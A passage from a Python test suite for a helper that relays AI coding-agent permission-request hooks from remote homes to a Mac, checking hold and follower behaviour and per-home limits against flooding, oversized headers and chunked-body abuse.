        self.assertTrue(wait_until(lambda: self.hub(owner).follower_count() == 1))
        client, event = self.hold_one(owner, owner_sink)
        self.assertIsNotNone(follower_sink.wait_for(is_hook("/hook/PermissionRequest")))
        self.drop_followers(owner)
        self.assertTrue(wait_until(lambda: self.hub(owner).follower_count() == 0))
        self.assertTrue(wait_until(lambda: self.hub(owner).follower_count() == 1))
        time.sleep(0.1)
        self.assertEqual(follower_sink.matching(is_resolved(event["rid"])), [])
        self.assertEqual(len(follower_sink.matching(is_hook("/hook/PermissionRequest"))), 1)
        follower.handle_reply({"rid": event["rid"], "body": self.DECISION})
        self.assertEqual(read_response(client)[2], self.DECISION)

    def test_follower_clears_rows_resolved_while_away(self):
        with mock.patch.object(helper, "LOCK_RETRY_SECONDS", 0.3):
            owner, owner_sink = self.relay()
            follower, follower_sink = self.relay()
            self.assertTrue(wait_until(lambda: self.hub(owner).follower_count() == 1))
            client, event = self.hold_one(owner, owner_sink)
            self.assertIsNotNone(follower_sink.wait_for(is_hook("/hook/PermissionRequest")))
            self.drop_followers(owner)
            self.assertTrue(wait_until(lambda: self.hub(owner).follower_count() == 0))
            owner.handle_reply({"rid": event["rid"], "body": self.DECISION})
            self.assertEqual(read_response(client)[2], self.DECISION)
            self.assertIsNotNone(follower_sink.wait_for(is_resolved(event["rid"])))

    # A Mac that has gone quiet: asleep, or its connection half open. sshd
    # keeps such a session for hours, so stdin EOF never comes, and a hold
    # would stall every Claude prompt on the host for the full hold time.

    def quiet_relay(self):
        clock = FakeClock()
        relay, sink = self.relay(clock=clock)
        return relay, sink, clock

    def test_quiet_mac_hold_is_answered_at_once(self):
        relay, sink, clock = self.quiet_relay()
        clock.advance(helper.MAC_QUIET_SECONDS + 1)
        client = self.post("PermissionRequest", {"session_id": "s1"})
        self.assertEqual(read_response(client)[2], {})
        event = sink.wait_for(is_hook("/hook/PermissionRequest"))
        self.assertIsNotNone(sink.wait_for(is_resolved(event["rid"])))
        self.assertEqual(self.hub(relay).pending, {})

    def test_mac_going_quiet_mid_hold_releases_it(self):
        relay, sink, clock = self.quiet_relay()
        client, event = self.hold_one(relay, sink)
        self.assertFalse(answered_within(client, 0.2))
        clock.advance(helper.MAC_QUIET_SECONDS + 1)
        self.assertEqual(read_response(client)[2], {})
        self.assertIsNotNone(sink.wait_for(is_resolved(event["rid"])))
        self.assertEqual(self.hub(relay).pending, {})

    def test_hearing_from_the_mac_keeps_it_live(self):
        relay, sink, clock = self.quiet_relay()
        clock.advance(helper.MAC_QUIET_SECONDS - 5)
        relay.heard()
        clock.advance(helper.MAC_QUIET_SECONDS - 5)
        client, event = self.hold_one(relay, sink)
        self.assertFalse(answered_within(client, 0.3))
        relay.handle_reply({"rid": event["rid"], "body": self.DECISION})
        self.assertEqual(read_response(client)[2], self.DECISION)

    def test_follower_answers_for_a_quiet_owner(self):
        owner, owner_sink, clock = self.quiet_relay()
        follower, follower_sink = self.relay()
        self.assertTrue(wait_until(lambda: self.hub(owner).follower_count() == 1))
        clock.advance(helper.MAC_QUIET_SECONDS + 1)
        client, event = self.hold_one(owner, owner_sink)
        self.assertFalse(answered_within(client, 0.3))
        self.assertIsNotNone(follower_sink.wait_for(is_hook("/hook/PermissionRequest")))
        follower.handle_reply({"rid": event["rid"], "body": self.DECISION})
        self.assertEqual(read_response(client)[2], self.DECISION)

    def full_follower(self, owner):
        """A follower of `owner` whose Mac is not reading, with as much
        waiting for it as may. Returns it, its sink, and the gate that has
        its Mac read again."""
        sink = EventSink()
        sink.gate = threading.Event()
        self.addCleanup(sink.gate.set)
        follower, _ = self.relay(sink)
        self.assertTrue(wait_until(lambda: self.hub(owner).follower_count() == 1))
        for n in range(6):
            read_response(self.post("Stop", {"n": n}))
        self.assertTrue(wait_until(lambda: not follower.has_room(self.home)))
        return follower, sink, sink.gate

    def test_a_request_one_mac_has_no_room_for_waits_for_the_other(self):
        # A laptop asleep with its connection open takes nothing in. Answering
        # {} for it would take the request off the screen of the Mac that is
        # awake, and every other request on that host with it.
        with mock.patch.object(helper, "EMIT_HOME_SHARE", 3):
            owner, owner_sink = self.relay()
            follower, follower_sink, gate = self.full_follower(owner)
            client, event = self.hold_one(owner, owner_sink)
            self.assertTrue(wait_until(lambda: self.hub(owner).follower_count() == 0))
            # Nor is that helper back before its Mac could be shown anything.
            with mock.patch.object(helper.HookHome, "connect_broker", return_value=None) as connect:
                self.assertFalse(answered_within(client, 0.3))
                connect.assert_not_called()
            # Awake again, that Mac is shown the request too, and may be the
            # one that answers it.
            gate.set()
            shown = follower_sink.wait_for(is_hook("/hook/PermissionRequest"))
            self.assertEqual(shown, event)
            self.assertEqual(follower.handle_reply({"rid": event["rid"], "body": self.DECISION}),
                             {"ok": True})
            self.assertEqual(read_response(client)[2], self.DECISION)

    def test_a_request_no_mac_has_room_for_is_let_go(self):
        # The owner's own Mac has gone quiet, and the only other cannot be
        # told of it.
        with mock.patch.object(helper, "EMIT_HOME_SHARE", 3):
            owner, owner_sink, clock = self.quiet_relay()
            self.full_follower(owner)
            clock.advance(helper.MAC_QUIET_SECONDS + 1)
            client = self.post("PermissionRequest", {"session_id": "s1"})
            self.assertEqual(read_response(client)[2], {})
            self.assertEqual(self.hub(owner).pending, {})

    def test_a_mac_that_was_never_told_does_not_keep_a_request_waiting(self):
        # It is awake, but it has as much waiting as it may, so the request
        # went to the other Mac alone, and that one has gone.
        with mock.patch.object(helper, "EMIT_HOME_SHARE", 3):
            blocked = EventSink()
            blocked.gate = threading.Event()
            self.addCleanup(blocked.gate.set)
            owner, _ = self.relay(blocked)
            for n in range(6):
                read_response(self.post("Stop", {"n": n}))
            self.assertTrue(wait_until(lambda: not owner.has_room(self.home)))
            follower, sink = self.relay()
            self.assertTrue(wait_until(lambda: self.hub(owner).follower_count() == 1))
            client = self.post("PermissionRequest", {"session_id": "s1"})
            self.assertIsNotNone(sink.wait_for(is_hook("/hook/PermissionRequest")))
            self.assertFalse(answered_within(client, 0.2))
            follower.close()
            self.assertEqual(read_response(client)[2], {})

    def test_quiet_mac_still_hears_events(self):
        # Answering at once is about the agent; the event still goes out,
        # so a Mac that wakes sees what happened.
        relay, sink, clock = self.quiet_relay()
        clock.advance(helper.MAC_QUIET_SECONDS + 1)
        read_response(self.post("Stop", {"session_id": "s1"}))
        self.assertIsNotNone(sink.wait_for(is_hook("/hook/Stop")))

    def test_every_request_counts_as_hearing_from_the_mac(self):
        clock = FakeClock()
        relay = helper.HookRelay(emit=EventSink(), clock=clock)
        self.relays.append(relay)
        clock.advance(helper.MAC_QUIET_SECONDS + 1)
        self.assertFalse(relay.mac_live())
        out = EventSink()
        with mock.patch.object(helper, "_OUT", out):
            helper.serve_requests(io.StringIO('{"cmd": "echo", "value": 1, "id": 1}\n'), relay)
        self.assertTrue(relay.mac_live())
        clock.advance(helper.MAC_QUIET_SECONDS + 1)
        with mock.patch.object(helper, "_OUT", out):
            helper.serve_requests(io.StringIO("not json\n"), relay)
        self.assertTrue(relay.mac_live())

    def test_quiet_window_outlasts_several_polls(self):
        # The Mac polls every 10 s. Three missed polls and some slack, so a
        # slow snapshot or one dropped poll never reads as a Mac gone away.
        self.assertGreaterEqual(helper.MAC_QUIET_SECONDS, 30)
        self.assertLess(helper.MAC_QUIET_SECONDS, helper.HOLD_SECONDS)

    def test_holds_are_capped_per_home(self):
        with mock.patch.object(helper, "MAX_HOLDS", 1):
            relay, sink = self.relay()
            first, _ = self.hold_one(relay, sink, {"session_id": "s1"})
            second = self.post("PermissionRequest", {"session_id": "s2"})
            self.assertEqual(read_response(second)[2], {})
            overflow = sink.wait_for(
                lambda e: e.get("event") == "hook" and e["body"].get("session_id") == "s2")
            self.assertIs(overflow["held"], False)
            self.assertIs(sink.wait_for(
                lambda e: e.get("event") == "hook" and e["body"].get("session_id") == "s1")["held"],
                True)
            self.assertFalse(answered_within(first, 0.1))

    def test_a_reply_nothing_waits_for_is_not_reported_as_delivered(self):
        # The Mac shows the row as answered on ok, so ok means a hold took
        # it, here or at the owner this helper follows.
        owner, owner_sink = self.relay()
        follower, follower_sink = self.relay()
        self.assertTrue(wait_until(lambda: self.hub(owner).follower_count() == 1))
        client, event = self.hold_one(owner, owner_sink)
        rid = event["rid"]
        self.assertIsNotNone(follower_sink.wait_for(is_hook("/hook/PermissionRequest")))
        for relay in (owner, follower):
            self.assertEqual(relay.handle_reply({"rid": "never-held", "body": {}}), self.NOBODY)
        self.assertEqual(follower.handle_reply({"rid": rid, "body": self.DECISION}), {"ok": True})
        self.assertEqual(read_response(client)[2], self.DECISION)
        # Over: neither the owner nor, once it has heard, the follower takes
        # another for it.
        self.assertIsNotNone(follower_sink.wait_for(is_resolved(rid)))
        self.assertIsNotNone(owner_sink.wait_for(is_resolved(rid)))
        for relay in (owner, follower):
            self.assertEqual(relay.handle_reply({"rid": rid, "body": self.DECISION}), self.NOBODY)

    def test_only_the_reply_that_counted_is_reported_as_delivered(self):
        # The second one comes before the first has woken the hold, when the
        # request is still listed though its answer is settled.
        relay, _ = self.relay()
        hub = self.hub(relay)
        held = helper.Held(None, b"")
        hub.pending["r1"] = held
        self.assertEqual(relay.handle_reply({"rid": "r1", "body": self.DECISION}), {"ok": True})
        self.assertEqual(relay.handle_reply({"rid": "r1", "body": {}}), self.NOBODY)
        self.assertEqual(held.body, self.DECISION)
        hub.pending.clear()

    def test_a_reply_that_cannot_reach_the_owner_is_not_reported_as_delivered(self):
        relay, _ = self.relay()
        hub = self.hub(relay)
        hub.relayed.add("r1")
        self.assertEqual(relay.handle_reply({"rid": "r1", "body": {}}), self.NOBODY)
        ours, theirs = socket.socketpair()
        self.addCleanup(theirs.close)
        self.addCleanup(ours.close)
        hub.broker = ours
        self.assertEqual(relay.handle_reply({"rid": "r1", "body": {}}), {"ok": True})
        self.assertEqual(json.loads(theirs.recv(65536)), {"type": "reply", "rid": "r1", "body": {}})
        ours.close()
        self.assertEqual(relay.handle_reply({"rid": "r1", "body": {}}), self.NOBODY)
        hub.broker = None
        hub.relayed.clear()

    def test_the_end_of_a_hold_names_its_home(self):
        owner, owner_sink = self.relay()
        follower, follower_sink = self.relay()
        self.assertTrue(wait_until(lambda: self.hub(owner).follower_count() == 1))
        client, event = self.hold_one(owner, owner_sink)
        self.assertIsNotNone(follower_sink.wait_for(is_hook("/hook/PermissionRequest")))
        owner.handle_reply({"rid": event["rid"], "body": {}})
        for sink in (owner_sink, follower_sink):
            self.assertEqual(sink.wait_for(is_resolved(event["rid"])),
                             {"event": "hook_resolved", "rid": event["rid"], "home": self.home})

    def test_non_object_bodies_are_answered_and_not_forwarded(self):
        relay, sink = self.relay()
        for raw in (b"[1, 2]", b'"text"', b"7", b"[" * 100000 + b"]" * 100000):
            self.assertEqual(read_response(self.post("Stop", raw=raw))[2], {}, raw[:10])
        self.assertEqual(read_response(self.post("Stop", {"last": 1}))[2], {})
        self.assertIsNotNone(sink.wait_for(is_hook("/hook/Stop")))
        self.assertEqual(len(sink.matching(lambda e: e.get("event") == "hook")), 1)
        self.assertIsNone(helper.parse_line(b"[" * 100000))


class HookBudgetTests(unittest.TestCase):
    """Every home's sockets are served by one root process, and any user
    can opt their home in with a marker file. One home's owner must not be
    able to use up that process's descriptors, threads or event queue and
    silence another home's hooks."""

    def setUp(self):
        self.base = os.path.realpath(tempfile.mkdtemp(dir="/tmp", prefix="sbq-"))
        self.addCleanup(shutil.rmtree, self.base, True)
        self.homes = []
        for name in ("a", "b"):
            home = os.path.join(self.base, name)
            os.makedirs(os.path.join(home, ".swarmbar"))
            open(os.path.join(home, ".swarmbar", "swarmbar-remote-hook.sh"), "w").close()
            self.homes.append(home)
        self.a, self.b = self.homes
        for patch in (
                mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": ":".join(self.homes)}),
                mock.patch.object(helper, "LOCK_RETRY_SECONDS", 0.05),
                mock.patch.object(helper, "SERVE_POLL_SECONDS", 0.05),
                mock.patch.object(helper, "HOLD_POLL_SECONDS", 0.05),
                mock.patch.object(helper, "peer_chain", return_value=["curl", "bash", "claude"]),
                mock.patch.object(helper, "peer_uid", side_effect=lambda sock: os.getuid()),
                mock.patch.object(helper, "agent_processes", return_value=[]),
                mock.patch.object(helper, "MAX_HOOK_CONNECTIONS", 4),
                mock.patch.object(helper, "MAX_FOLLOWERS", 2),
                mock.patch.object(helper, "HOOK_REQUEST_SECONDS", 0.5)):
            patch.start()
            self.addCleanup(patch.stop)
        self.sink = EventSink()
        # Stopped unless a test moves it, so a home's allowance over time
        # is exactly its burst however slowly the test runs.
        self.clock = FakeClock()
        self.relay = helper.HookRelay(emit=self.sink, clock=self.clock)
        self.addCleanup(self.relay.close)
        self.relay.refresh()
        self.clients = []
        self.addCleanup(lambda: [client.close() for client in self.clients])

    def connect(self, home, name="hook.sock"):
        client = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        client.settimeout(5)
        client.connect(os.path.join(home, ".swarmbar", name))
        self.clients.append(client)
        return client

    def test_connections_over_a_homes_budget_are_closed_at_once(self):
        for _ in range(helper.MAX_HOOK_CONNECTIONS):
            self.connect(self.a)
        time.sleep(0.2)
        self.assertTrue(connection_dropped(self.connect(self.a)))
        # The other home is answered as if nothing were happening.
        client = post_hook(self.b, "Stop", {"session_id": "s"})
        self.clients.append(client)
        self.assertTrue(answered_within(client, AT_ONCE))
        self.assertEqual(read_response(client)[2], {})
        # And its held request still reaches the Mac.
        held = post_hook(self.b, "PermissionRequest", {"session_id": "s1"})
        self.clients.append(held)
        self.assertIsNotNone(self.sink.wait_for(
            lambda e: e.get("event") == "hook" and e.get("home") == self.b and e.get("held")))

    def test_followers_over_a_homes_budget_are_closed_at_once(self):
        for _ in range(helper.MAX_FOLLOWERS):
            follower = self.connect(self.a, "broker.sock")
            self.assertTrue(follower.recv(65536))
        self.assertTrue(wait_until(
            lambda: self.relay.hubs[self.a].follower_count() == helper.MAX_FOLLOWERS))
        self.assertTrue(connection_dropped(self.connect(self.a, "broker.sock")))
        self.assertEqual(self.relay.hubs[self.a].follower_count(), helper.MAX_FOLLOWERS)

    def test_a_request_trickled_in_is_dropped_at_its_deadline(self):
        client = self.connect(self.a)
        began = time.monotonic()
        dropped = False
        for character in "POST /hook/Stop HTTP/1.1\r\nHost: swarmbar\r\nX-Pad: " + "x" * 200:
            try:
                client.sendall(character.encode("ascii"))
            except OSError:
                dropped = True
                break
            readable, _, _ = select.select([client], [], [], 0.05)
            if readable:
                dropped = client.recv(1) == b""
                break
        self.assertTrue(dropped)
        # All of it would take longer than twelve.
        self.assertLess(time.monotonic() - began, AT_ONCE)

    def grok_index(self, home, text):
        os.makedirs(os.path.join(home, ".grok"), exist_ok=True)
        with open(os.path.join(home, ".grok", "active_sessions.json"), "w") as handle:
            handle.write(text)

    def test_one_homes_grok_index_cannot_stall_another_homes_answer(self):
        # Home a's index is the heaviest one the helper reads: digits up to
        # nearly GROK_INDEX_MAX_BYTES. Home b's Grok must still hear {}
        # well inside the 3 seconds Grok waits before taking a hook as
        # consent.
        self.grok_index(self.a, "[" + "7" * (helper.GROK_INDEX_MAX_BYTES - 2) + "]")
        self.grok_index(self.b, json.dumps({"sessions": [{"id": "g1"}]}))
        # Timed from before home a's request: the servers run in this
        # process, so a stall holding the GIL stalls this thread too, and
        # a clock started after it would never see it.
        began = time.monotonic()
        heavy = post_hook(self.a, "PermissionRequest", {"session_id": "s1"})
        self.clients.append(heavy)
        time.sleep(0.2)
        victim = post_hook(self.b, "PermissionRequest", {"session_id": "g1"})
        self.clients.append(victim)
        self.assertTrue(answered_within(victim, 2.5))
        self.assertEqual(read_response(victim)[2], {})
        self.assertLess(time.monotonic() - began, 2.5)

    def test_decisions_past_their_deadline_count_against_their_home(self):
        # A decision that never ends is answered {} at its deadline, but
        # its thread lives on. Past the home's share no more are started.
        gate = threading.Event()
        self.addCleanup(gate.set)
        started = []
        original = helper.HookHome.permission_check

        def check(hub, sock, body):
            if hub.home == self.a:
                started.append(1)
                gate.wait(BLOCKED_SECONDS)
                return [], False, None
            return original(hub, sock, body)
        with mock.patch.object(helper.HookHome, "permission_check", check), \
                mock.patch.object(helper, "DECIDE_SECONDS", 0.1), \
                mock.patch.object(helper, "MAX_HOOK_CONNECTIONS", 64):
            for _ in range(helper.MAX_DECIDING + 4):
                client = post_hook(self.a, "PermissionRequest", {"session_id": "s1"})
                self.clients.append(client)
                self.assertEqual(read_response(client)[2], {})
            self.assertEqual(len(started), helper.MAX_DECIDING)
            self.grok_index(self.b, json.dumps({"sessions": [{"id": "g1"}]}))
            client = post_hook(self.b, "PermissionRequest", {"session_id": "g1"})
            self.clients.append(client)
            self.assertTrue(answered_within(client, AT_ONCE))
            gate.set()
            # Once those threads end, the home has its share again.
            self.assertTrue(wait_until(lambda: self.relay.hubs[self.a].deciding == 0))
            client = post_hook(self.a, "PermissionRequest", {"session_id": "s1"})
            self.clients.append(client)
            read_response(client)
            self.assertEqual(len(started), helper.MAX_DECIDING + 1)

    def test_one_home_cannot_fill_the_queue_to_the_mac(self):
        self.sink.gate = threading.Event()
        self.addCleanup(self.sink.gate.set)
        taken = [self.relay.emit({"event": "hook", "home": self.a, "n": n})
                 for n in range(helper.EMIT_QUEUE_SIZE)]
        self.assertLessEqual(sum(taken), helper.EMIT_HOME_SHARE + 1)
        self.assertTrue(self.relay.emit({"event": "hook", "home": self.b, "held": True}))
        self.sink.gate.set()
        self.assertIsNotNone(self.sink.wait_for(lambda e: e.get("home") == self.b))
        # Once the Mac has taken them, the home has its share again.
        self.assertTrue(wait_until(lambda: self.relay.emit({"event": "hook", "home": self.a})))

    def from_home(self, home, event="hook"):
        return self.sink.matching(lambda e: e.get("event") == event and e.get("home") == home)

    def ask(self, home, event="PermissionRequest", body=None):
        client = post_hook(home, event, body or {"session_id": "s1"})
        self.clients.append(client)
        return client

    def test_a_flooding_home_is_held_to_its_rate_and_costs_no_other(self):
        # The Mac takes each line the moment it is written here, so nothing
        # ever waits and only the rate can hold the flood.
        with mock.patch.object(helper, "HOME_EVENT_BURST", 20), \
                mock.patch.object(helper, "HOME_EVENTS_PER_SECOND", 5):
            for n in range(60):
                self.assertEqual(read_response(self.ask(self.a, "Stop", {"n": n}))[2], {})
            self.assertTrue(wait_until(lambda: len(self.from_home(self.a)) == 20))
            # Another home's request gets through and is answered as ever.
            held = self.ask(self.b)
            asked = self.sink.wait_for(lambda e: e.get("home") == self.b and e.get("held"))
            self.assertIsNotNone(asked)
            self.assertEqual(self.relay.handle_reply({"rid": asked["rid"], "body": {"x": 1}}),
                             {"ok": True})
            self.assertEqual(read_response(held)[2], {"x": 1})
            # What was over is counted, against the home that sent it alone.
            warnings = [w for w in self.relay.refresh() if "dropped" in w]
            self.assertEqual(len(warnings), 1, warnings)
            self.assertIn("40", warnings[0])
            self.assertIn(self.a, warnings[0])
            self.assertEqual([w for w in self.relay.refresh() if "dropped" in w], [])
            # A second later the home may send its rate more, and no more.
            self.clock.advance(1)
            for n in range(20):
                read_response(self.ask(self.a, "Stop", {"n": n}))
            everything_written(self.relay, self.sink)
            self.assertEqual(len(self.from_home(self.a)), 25)

    def send(self, home, request):
        """One whole request as given, and what came back: the body of the
        answer, or None for a connection closed without one."""
        client = self.connect(home)
        try:
            client.sendall(request)
        except OSError:
            # Closed on it before all of it was read.
            pass
        try:
            answer = read_response(client)
        except OSError:
            return None
        return answer and answer[2]

    def events_after(self, home, requests):
        """How many of `requests`, sent one after another, reach the Mac."""
        before = len(self.from_home(home))
        for request in requests:
            self.send(home, request)
            everything_written(self.relay, self.sink)
        return len(self.from_home(home)) - before

    def request(self, body=b"{}", head=b"", event=b"Stop"):
        return (b"POST /hook/%s HTTP/1.1\r\nHost: s\r\n%sContent-Length: %d\r\n\r\n%s"
                % (event, head, len(body), body))

    def test_a_home_is_held_to_its_bytes_over_time(self):
        # 40 KB as it comes, and 40 KB again on its way to the Mac.
        body = self.request(json.dumps({"session_id": "s1", "pad": "x" * 40000}).encode())
        with mock.patch.object(helper, "HOME_BYTE_BURST", 200000), \
                mock.patch.object(helper, "HOME_BYTES_PER_SECOND", 50000):
            self.assertEqual(self.events_after(self.a, [body] * 5), 2)
            self.assertEqual(self.events_after(self.b, [body]), 1)
            self.clock.advance(1)
            self.assertEqual(self.events_after(self.a, [body] * 2), 1)

    def test_everything_a_request_carries_is_counted(self):
        # The body was all that counted. A header, or an event's name, went
        # to the Mac with it for nothing, 64 times a second.
        with mock.patch.object(helper, "HOME_BYTE_BURST", 200000), \
                mock.patch.object(helper, "HOME_BYTES_PER_SECOND", 1):
            for request in (self.request(head=b"X-Claude-Account: " + b"a" * 45000 + b"\r\n"),
                            self.request(event=b"S" * 45000),
                            self.request(head=b"X-Other: " + b"a" * 60000 + b"\r\n")):
                self.relay.shares.clear()
                self.assertLessEqual(self.events_after(self.a, [request] * 5), 3, request[:40])
                self.relay.shares.clear()

    def test_what_an_event_grows_to_on_its_way_is_counted(self):
        # python writes a byte outside ASCII as six, so what is cheap to
        # send need not be cheap to pass on.
        plain = self.request(b'{"pad": "' + b"x" * 10000 + b'"}')
        grown = self.request(b'{"pad": "' + b"\x7f" * 10000 + b'"}')
        with mock.patch.object(helper, "HOME_BYTE_BURST", 100000), \
                mock.patch.object(helper, "HOME_BYTES_PER_SECOND", 1):
            self.assertEqual(self.events_after(self.a, [plain] * 8), 5)
            self.assertEqual(self.events_after(self.b, [grown] * 8), 2)

    def test_an_account_longer_than_a_follower_takes_is_not_passed_on(self):
        # http.server joins the lines of a folded header, so one could be as
        # long as a hundred of them.
        line = b"a" * 40000
        folded = b"X-Claude-Account: " + line + b"\r\n " + line + b"\r\n"
        self.assertEqual(self.send(self.a, self.request(head=folded)), {})
        self.assertEqual(everything_written(self.relay, self.sink), [])
        self.assertEqual(self.send(self.a, self.request(
            head=b"X-Claude-Account: " + line + b"\r\n")), {})
        self.assertEqual([e["account"] for e in everything_written(self.relay, self.sink)],
                         [line.decode()])

    def test_a_head_of_more_than_its_share_is_cut_off(self):
        # A hundred lines of 64 KB are what http.server takes by itself, from
        # each of 64 connections.
        lines = b"".join(b"X-%d: %s\r\n" % (n, b"y" * 60000) for n in range(20))
        client = self.connect(self.a)
        try:
            client.sendall(self.request(head=lines))
        except OSError:
            pass
        self.assertTrue(wait_until(lambda: not self.relay.hubs[self.a].servers[0].active))
        self.assertEqual(everything_written(self.relay, self.sink), [])
        # As many lines as a client sends, or twice that, are no trouble.
        lines = b"".join(b"X-%d: y\r\n" % n for n in range(60))
        self.assertEqual(self.send(self.a, self.request(head=lines)), {})
        self.assertEqual(len(everything_written(self.relay, self.sink)), 1)

    def chunked(self, chunks, trailers=b""):
        return (b"POST /hook/Stop HTTP/1.1\r\nHost: s\r\nTransfer-Encoding: chunked\r\n\r\n"
                + b"".join(b"%x\r\n%s\r\n" % (len(chunk), chunk) for chunk in chunks)
                + b"0\r\n" + trailers + b"\r\n")

    def test_a_body_in_more_chunks_than_a_client_sends_is_not_read(self):
        # Each is a few lines of python however little it holds. 256 KB a
        # byte at a time, from every connection a home may have, stopped the
        # helper for every other home until the Mac ended it.
        body = b'{"session_id": "s1", "pad": "%s"}' % (b"x" * 5000)
        by = lambda size: [body[i:i + size] for i in range(0, len(body), size)]
        self.assertEqual(self.send(self.a, self.chunked(by(64), b"X-After: 1\r\n")), {})
        self.assertEqual([e["body"] for e in everything_written(self.relay, self.sink)],
                         [json.loads(body)])
        reads = []
        real = helper.CountedReader.read
        with mock.patch.object(helper.CountedReader, "read",
                               lambda reader, size=-1: (reads.append(size), real(reader, size))[1]):
            self.send(self.a, self.chunked(by(1)))
            self.assertTrue(wait_until(lambda: not self.relay.hubs[self.a].servers[0].active))
        self.assertLessEqual(len(reads), helper.MAX_HOOK_CHUNKS + 1)
        self.assertEqual(len(everything_written(self.relay, self.sink)), 1)

    def test_what_follows_the_last_chunk_is_read_a_few_lines_of(self):
        lines = []
        real = helper.CountedReader.readline
        with mock.patch.object(helper.CountedReader, "readline",
                               lambda reader, size=-1: (lines.append(size), real(reader, size))[1]):
            self.assertIn(self.send(self.a, self.chunked([b"{}"], b"a: b\r\n" * 5000)), ({}, None))
        self.assertLessEqual(len(lines), 10 + helper.MAX_HOOK_TRAILERS)

    def costly(self, seconds, name="parse_line"):
        """Has every call of one of the helper's functions take the thread
        that makes it this much processor time, and counts them."""
        clock, calls, real = ThreadClock(), [], getattr(helper, name)

        def work(*args, **kwargs):
            calls.append(args)
            clock.spend(seconds)
            return real(*args, **kwargs)
        for patch in (mock.patch.object(helper, "thread_seconds", clock),
                      mock.patch.object(helper, name, work)):
            patch.start()
            self.addCleanup(patch.stop)
        return calls

    def test_a_home_past_its_time_is_turned_away_at_once_and_no_other_is(self):
        # What a home sends is cheap for it and can be dear to take, and the
        # threads of every home, the request loop's included, run one at a
        # time. Here each request takes a second of the processor.
        calls = self.costly(1)
        for _ in range(helper.HOME_WORK_BURST + 1):
            # The last is taken while the home owes nothing yet.
            self.assertEqual(read_response(self.ask(self.a, "Stop"))[2], {})
        self.assertTrue(wait_until(lambda: self.relay.shares[self.a].work == -1))
        began = time.monotonic()
        for event in (b"Stop", b"PermissionRequest", b"OpenCodePermission"):
            self.assertIsNone(self.send(self.a, self.request(event=event)))
        # Kept waiting instead, a Grok of theirs would take it for consent.
        self.assertLess(time.monotonic() - began, 2)
        # Meanwhile the other home is served as ever.
        self.assertEqual(read_response(self.ask(self.b, "Stop"))[2], {})
        self.assertEqual(len(calls), helper.HOME_WORK_BURST + 2)
        # What was turned away is counted, against that home alone.
        dropped = [w for w in self.relay.refresh() if "dropped" in w]
        self.assertEqual(len(dropped), 1, dropped)
        self.assertIn("dropped 3 hook events from %s" % self.a, dropped[0])
        # Once it has paid, it is heard again.
        self.clock.advance(1 / helper.HOME_WORK_PER_SECOND)
        self.assertEqual(read_response(self.ask(self.a, "Stop"))[2], {})
        self.assertEqual(len(calls), helper.HOME_WORK_BURST + 3)

    def test_requests_accepted_together_are_not_all_gone_through(self):
        # As many as a home may have can be in before the first is counted,
        # and one after another they were many times its share.
        clock, gate, calls, parse = ThreadClock(), threading.Event(), [], helper.parse_line
        self.addCleanup(gate.set)

        def costly(line):
            calls.append(line)
            gate.wait(5)
            clock.spend(helper.HOME_WORK_BURST + 1)
            return parse(line)
        with mock.patch.object(helper, "thread_seconds", clock), \
                mock.patch.object(helper, "parse_line", costly):
            clients = [self.ask(self.a, "Stop") for _ in range(helper.MAX_HOOK_CONNECTIONS)]
            server = self.relay.hubs[self.a].servers[0]
            self.assertTrue(wait_until(lambda: server.active == len(clients)))
            gate.set()
            # All are answered at once, and the first alone was looked at.
            for client in clients:
                self.assertEqual(read_response(client)[2], {})
            self.assertEqual(len(calls), 1)
        self.assertEqual(len(everything_written(self.relay, self.sink)), 1)

    def test_a_request_is_answered_when_its_turn_does_not_come(self):
        # Behind a queue of the longest bodies there are, a home's own Grok
        # would wait past the 3 seconds it takes for consent.
        with mock.patch.object(helper, "TURN_SECONDS", 0.1), \
                mock.patch.object(helper, "parse_line") as parse, \
                self.relay.hubs[self.a].turn:
            for event in (b"PermissionRequest", b"Stop"):
                self.assertEqual(self.send(self.a, self.request(event=event)), {})
            parse.assert_not_called()
        self.assertTrue(any("dropped 2 hook events from %s" % self.a in w for w in self.relay.refresh()))
        self.assertEqual(everything_written(self.relay, self.sink), [])
        self.assertLess(helper.TURN_SECONDS + helper.DECIDE_SECONDS, 3)

    def test_turning_a_home_away_takes_next_to_no_time(self):
        # Whoever makes the connections can do nothing else, and closing them
        # as fast as they came would be a thread that never rests.
        self.costly(helper.HOME_WORK_BURST + 1)
        read_response(self.ask(self.a, "Stop"))
        hub = self.relay.hubs[self.a]
        self.assertTrue(wait_until(lambda: self.relay.shares[self.a].work < 0))
        waits = []
        stopped, hub.stopped = hub.stopped, mock.Mock()
        self.addCleanup(setattr, hub, "stopped", stopped)
        hub.stopped.wait.side_effect = waits.append
        for _ in range(5):
            self.assertIsNone(self.send(self.a, self.request()))
        self.assertEqual(waits, [helper.REFUSAL_SECONDS] * 5)
        # Sixteen may be waiting to be accepted, each behind the others.
        self.assertLess(16 * helper.REFUSAL_SECONDS, 1)

    def test_the_end_of_a_hold_waits_for_no_turn(self):
        # A row goes on offering Approve until it is out, and what its home
        # has yet to pay for can be a long wait.
        held = self.ask(self.a)
        asked = self.sink.wait_for(lambda e: e.get("home") == self.a and e.get("held"))
        with self.relay.hubs[self.a].turn:
            self.assertEqual(self.relay.handle_reply({"rid": asked["rid"], "body": {"x": 1}}),
                             {"ok": True})
            self.assertEqual(read_response(held)[2], {"x": 1})
            self.assertIsNotNone(self.sink.wait_for(is_resolved(asked["rid"])))

    def test_a_request_that_comes_to_nothing_is_paid_for(self):
        # Its chunks are none, so it never counts as an event, but it had to
        # be read to find that out.
        self.costly(helper.HOME_WORK_BURST + 1, "read_hook_body")
        broken = self.request(b"zz\r\n").replace(b"Content-Length: 4", b"Transfer-Encoding: chunked")
        self.assertEqual(self.send(self.a, broken), {})
        self.assertTrue(wait_until(lambda: self.relay.shares[self.a].work == -1))
        self.assertIsNone(self.send(self.a, self.request()))
        self.assertEqual(self.send(self.b, self.request()), {})

    def test_a_decision_is_paid_for_by_its_home(self):
        # It runs on a thread of its own, and how long it takes is up to what
        # the home keeps in its Grok state.
        self.costly(2, "names_session")
        self.grok_index(self.a, "{}")
        client = self.ask(self.a)
        self.assertIsNotNone(self.sink.wait_for(lambda e: e.get("home") == self.a))
        self.assertAlmostEqual(self.relay.shares[self.a].work, helper.HOME_WORK_BURST - 2, places=1)
        client.close()

    def test_a_homes_requests_are_gone_through_one_at_a_time(self):
        # Each thread that is busy gets the same turn, so as many of one
        # home's as it has connections left other homes a small part.
        busy, most, lock = [0], [0], threading.Lock()
